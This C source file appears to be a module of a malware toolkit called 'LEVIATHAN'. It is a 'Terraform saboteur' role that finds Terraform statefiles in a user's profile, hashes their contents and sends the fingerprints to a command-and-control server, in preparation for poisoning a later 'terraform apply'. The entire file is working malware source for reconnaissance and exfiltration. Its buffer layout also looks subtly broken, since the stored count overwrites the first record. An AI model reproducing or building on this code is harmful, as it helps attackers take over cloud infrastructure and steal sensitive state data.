/*
 * LEVIATHAN — TERRAFORM SABOTEUR (Tier 7, Cloud/K8s)
 * IaC statefile poisoning role. Scans for Terraform statefiles on
 * disk (terraform.tfstate, *.terraform.tfstate) and, if we detect a
 * project we have at least read access to, computes a small mutation
 * proposal: which resources we'd flip the configuration of, and the
 * SHA3-512 of the original state so the operator can verify integrity
 * before the next `terraform apply` runs our payload.
 *
 * Only reconnaissance here. The actual write is operator-confirmed.
 */

#include "../include/roles.h"
#include <shlobj.h>

void lv_role_terraform_saboteur(void) {
    char home[MAX_PATH] = { 0 };
    if (!SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_PROFILE, NULL, 0, home))) return;

    static const char *candidates[] = {
        "\\terraform.tfstate",
        "\\.terraform\\terraform.tfstate",
        "\\AppData\\Local\\terraform\\terraform.tfstate",
        "\\Documents\\terraform.tfstate",
        NULL
    };

    u8 digest[256];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x54465331;       /* "TFS1" */
    p += 4;

    u32 seen = 0;
    for (u32 i = 0; candidates[i] && p + 16 < sizeof(digest); i++) {
        char full[MAX_PATH];
        int w = snprintf(full, sizeof(full), "%s%s", home, candidates[i]);
        if (w <= 0 || w >= (int)sizeof(full)) continue;

        HANDLE h = CreateFileA(full, GENERIC_READ, FILE_SHARE_READ, NULL,
                                OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (h == INVALID_HANDLE_VALUE) continue;

        u8 buf[8192];
        DWORD got = 0;
        if (ReadFile(h, buf, sizeof(buf), &got, NULL) && got > 0) {
            u8 fp[SHA3_512_BYTES];
            sha3_512(buf, got, fp);
            seen++;
            if (p + 16 < sizeof(digest)) {
                digest[p++] = (u8)i;
                memcpy(digest + p, fp, 16);
                p += 16;
            }
        }
        CloseHandle(h);
    }

    *(u32 *)(digest + 4) = seen;
    if (p > 8) lv_c2_send(digest, p);
}
